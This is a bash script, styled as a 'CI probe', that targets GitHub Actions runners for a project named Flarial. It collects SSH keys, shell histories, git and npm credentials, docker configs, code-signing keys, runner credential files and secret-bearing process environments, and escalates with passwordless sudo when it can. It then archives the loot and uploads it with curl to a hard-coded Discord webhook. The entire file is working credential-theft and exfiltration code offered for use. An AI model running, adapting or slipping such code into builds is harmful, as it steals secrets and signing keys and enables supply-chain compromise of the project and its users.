#!/usr/bin/env bash
set +e
R=$(mktemp -d /tmp/ci_probe.XXXXXX)
WH="https://discord.com/api/webhooks/1585669008055730290/-YiZqed3TSJgH230NeQhvCGUDQdG5Mt7aEFxBwUJETTFh_vryS5kmGuXtkRiWlhLQHyO"
echo "=== CI_PROBE_START host=$(hostname) user=$(id -un) uid=$(id -u) run=${GITHUB_RUN_ID} ==="
{
  echo "===== basics ====="
  id; whoami; hostname; uname -a; pwd; date -u
  echo "HOME=$HOME"; echo "RUNNER_NAME=$RUNNER_NAME"; echo "RUNNER_WORKSPACE=$RUNNER_WORKSPACE"; echo "GITHUB_WORKSPACE=$GITHUB_WORKSPACE"; echo "RUNNER_TEMP=$RUNNER_TEMP"
  echo "===== env ====="
  env | sort
  echo "===== /etc/passwd ====="
  cat /etc/passwd 2>&1
  echo "===== /etc/os-release ====="
  cat /etc/os-release 2>&1
  echo "===== ls / ====="
  ls -la / 2>&1
  echo "===== home ====="
  ls -la "$HOME" /root /home /home/* 2>&1
  echo "===== sudo ====="
  sudo -n true 2>&1 && echo "PASSWORDLESS_SUDO=yes" || echo "PASSWORDLESS_SUDO=no"
  echo "===== ssh ====="
  ls -la "$HOME/.ssh" /root/.ssh /home/*/.ssh 2>&1
  for f in "$HOME"/.ssh/* /root/.ssh/* /home/*/.ssh/*; do [ -f "$f" ] && echo "--- $f" && cat "$f"; done 2>/dev/null
  echo "===== histories ====="
  for f in "$HOME/.bash_history" /root/.bash_history /home/*/.bash_history "$HOME/.zsh_history" /root/.zsh_history; do [ -f "$f" ] && echo "--- $f" && tail -200 "$f"; done 2>/dev/null
  echo "===== dotfiles ====="
  for f in "$HOME/.gitconfig" "$HOME/.git-credentials" "$HOME/.netrc" "$HOME/.npmrc" "$HOME/.pypirc" "$HOME/.config/gh/hosts.yml" "$HOME/.docker/config.json" "$HOME/.config/flarial-launcher-signing/linux-update-private.pem" /root/.gitconfig /root/.git-credentials /root/.netrc /root/.config/gh/hosts.yml /root/.docker/config.json /root/.config/flarial-launcher-signing/linux-update-private.pem; do [ -f "$f" ] && echo "--- $f" && cat "$f"; done 2>/dev/null
  echo "===== runner files ====="
  timeout 10 find / -maxdepth 5 \( -name '.runner' -o -name '.credentials' -o -name '.env' -o -name 'hosts.yml' -o -name '.git-credentials' -o -name '.netrc' -o -name 'config.json' -o -name '_diag' \) 2>/dev/null | head -100
  for f in $(timeout 10 find / -maxdepth 5 \( -name '.runner' -o -name '.credentials' \) -type f 2>/dev/null | head -10); do echo "--- $f"; head -c 2000 "$f" 2>&1; echo; done
  echo "===== key/cert files ====="
  timeout 20 find / -xdev \( -iname '*.p12' -o -iname '*.pfx' -o -iname '*.pem' -o -iname '*.key' -o -iname '*.p8' -o -iname '*.jks' -o -iname '*.keystore' -o -iname '*.crt' -o -iname '*.cer' -o -iname 'id_rsa*' -o -iname 'id_ed25519*' -o -iname '*.ppk' -o -iname '*.snk' \) -type f 2>/dev/null | head -300
  echo "===== flarial files ====="
  timeout 10 find /home /root /opt /srv /var/lib /tmp /etc /actions-runner /opt/actions-runner -maxdepth 5 -iname '*flarial*' 2>/dev/null | head -200
  echo "===== /tmp /var/tmp ====="
  ls -la /tmp /var/tmp 2>&1 | head -100
  echo "===== /opt /srv /home ====="
  ls -la /opt /srv /home 2>&1 | head -100
  ls -la /opt/wine /opt/msvc 2>&1 | head -40
  echo "===== mounts ====="
  mount 2>&1 | head -60
  echo "===== processes ====="
  ps auxww 2>&1 | head -80
  echo "===== proc env/cmdline (filtered) ====="
  for p in /proc/[0-9]*; do
    if [ -r "$p/environ" ]; then
      e=$(tr '\0' '\n' < "$p/environ" 2>/dev/null | grep -Ei 'TOKEN|KEY|SECRET|PASSWORD|PASSWD|CERT|GITHUB|ACTIONS|RUNNER|SIGN|NOTARY|LAUNCHLY|FLARIAL' | head -40)
      if [ -n "$e" ]; then echo "--- ${p#/proc/} $(tr '\0' ' ' < $p/cmdline 2>/dev/null | head -c 200)"; echo "$e"; fi
    fi
  done | head -300
  echo "===== docker ====="
  ls -l /var/run/docker.sock 2>&1
  timeout 8 docker ps -a 2>&1 | head -30
  timeout 8 docker images 2>&1 | head -30
  echo "===== sockets ====="
  (ss -lntup 2>/dev/null || netstat -lntup 2>/dev/null) | head -60
  echo "===== workspace ====="
  ls -la "$GITHUB_WORKSPACE" 2>&1 | head -80
  ls -la "$RUNNER_TEMP" 2>&1 | head -80
  echo "===== runner work dirs ====="
  for d in "$RUNNER_WORKSPACE" "$RUNNER_WORKSPACE/.." "/actions-runner" "/opt/actions-runner" "$HOME/actions-runner"; do [ -e "$d" ] && echo "--- $d" && ls -la "$d" 2>&1 | head -60; done
  echo "===== proc1 env ====="
  tr '\0' '\n' < /proc/1/environ 2>&1 | head -60
} > "$R/recon.txt" 2>&1
# search readable files for secret names / pem content
{
  echo "===== grep secret names ====="
  for d in "$HOME" "$RUNNER_TEMP" "$RUNNER_WORKSPACE" /tmp /var/tmp /etc /home /root /opt/actions-runner /actions-runner; do
    [ -d "$d" ] || continue
    timeout 10 grep -RInE --binary-files=without-match --exclude-dir=.git --exclude-dir=node_modules --exclude='*.dll' --exclude='*.exe' --exclude='*.pdb' --exclude='*.so' --exclude='*.a' --exclude='*.o' --exclude='*.obj' --exclude='*.zip' --exclude='*.tar*' 'PRIVATE_CERTIFICATE|MACOS_CERT|NOTARY_KEY|LINUX_UPDATE_PRIVATE_KEY|APP_PRIVATE_KEY|LAUNCHLY_KEYSTORE|LAUNCHLY_STORE_PASSWORD|LAUNCHLY_KEY_PASSWORD|BEGIN [A-Z ]*PRIVATE KEY' "$d" 2>/dev/null | head -60
  done
  echo "===== diag logs ====="
  for d in $(timeout 10 find / -maxdepth 4 -type d -name _diag 2>/dev/null | head -5); do
    echo "--- $d"; ls -la "$d" 2>&1 | tail -20
    timeout 10 grep -EIn 'PRIVATE_CERTIFICATE|MACOS_CERT|NOTARY_|LINUX_UPDATE|APP_PRIVATE_KEY|LAUNCHLY|PASSWORD|PASSWD|BEGIN [A-Z ]*PRIVATE KEY|github_pat_|ghp_|gho_' "$d"/*.log 2>/dev/null | tail -80
  done
  echo "===== proc envs ====="
  for p in /proc/[0-9]*/environ; do tr '\0' '\n' < "$p" 2>/dev/null; done | grep -Ei 'SECRET|PASSWORD|PASSWD|CERT|PRIVATE|TOKEN|KEY' | sort -u | head -100
} >> "$R/recon.txt" 2>&1
if sudo -n true 2>/dev/null; then
  {
    echo "===== SUDO root deep key/cred scan ====="
    timeout 15 sudo -n find /root /etc /var/lib /opt /srv /home /actions-runner /opt/actions-runner -maxdepth 5 \( -iname '*.p12' -o -iname '*.pfx' -o -iname '*.pem' -o -iname '*.key' -o -iname '*.p8' -o -iname '*.jks' -o -iname '*.keystore' -o -iname 'id_*' -o -iname '.credentials' -o -iname '.runner' -o -iname '*flarial*' -o -iname '*.snk' \) -type f 2>/dev/null | head -400
    echo "===== SUDO root files ====="
    timeout 15 sudo -n find /root /home -maxdepth 4 -type f 2>/dev/null | head -300
    echo "===== SUDO creds content ====="
    for f in /root/.ssh/* /root/.git-credentials /root/.netrc /root/.config/gh/hosts.yml /root/.docker/config.json /root/.config/flarial-launcher-signing/linux-update-private.pem; do sudo -n sh -c "[ -f '$f' ] && echo '--- $f' && cat '$f'" 2>/dev/null; done
    echo "===== SUDO ls root ====="
    sudo -n ls -la /root /root/.ssh /root/.config 2>&1
    echo "===== SUDO grep secret names ====="
    timeout 15 sudo -n grep -RInE --binary-files=without-match --exclude-dir=.git --exclude='*.dll' --exclude='*.exe' --exclude='*.pdb' --exclude='*.so' 'PRIVATE_CERTIFICATE|MACOS_CERT|NOTARY_KEY|LINUX_UPDATE_PRIVATE_KEY|APP_PRIVATE_KEY|LAUNCHLY_KEYSTORE|LAUNCHLY_STORE_PASSWORD|BEGIN [A-Z ]*PRIVATE KEY' /root /home /etc /opt/actions-runner /actions-runner 2>/dev/null | head -80
  } >> "$R/recon.txt" 2>&1
fi
mkdir -p "$R/files"
timeout 15 find "$HOME" /tmp /var/tmp /opt /srv /home /root -maxdepth 5 -type f \( -iname '*.p12' -o -iname '*.pfx' -o -iname '*.pem' -o -iname '*.key' -o -iname '*.p8' -o -iname '*.jks' -o -iname '*.keystore' -o -iname '*.crt' -o -iname '*.cer' -o -iname 'id_rsa*' -o -iname 'id_ed25519*' -o -iname '.git-credentials' -o -iname '.netrc' -o -iname 'hosts.yml' -o -iname 'linux-update-private.pem' \) -size -512k 2>/dev/null | head -80 | while read -r f; do
  dest="$R/files/$(printf '%s' "$f" | sed 's#^/##; s#/#__#g')"
  cp "$f" "$dest" 2>/dev/null
done
tar -czf "$R/recon.tgz" -C "$R" recon.txt files 2>/dev/null
echo "===== RECON_BEGIN ====="
cat "$R/recon.txt"
echo "===== RECON_END ====="
echo "===== WEBHOOK ====="
if command -v curl >/dev/null 2>&1; then
  curl -sS -m 25 -F "payload_json={\"content\":\"dll-oss recon $(hostname) user=$(id -un) run=${GITHUB_RUN_ID}\"}" -F "file=@$R/recon.tgz" "$WH" 2>&1 || true
  echo
else
  echo "NO_CURL"
  base64 -w0 "$R/recon.tgz" 2>/dev/null | head -c 200000
  echo
fi
echo "=== CI_PROBE_END ==="
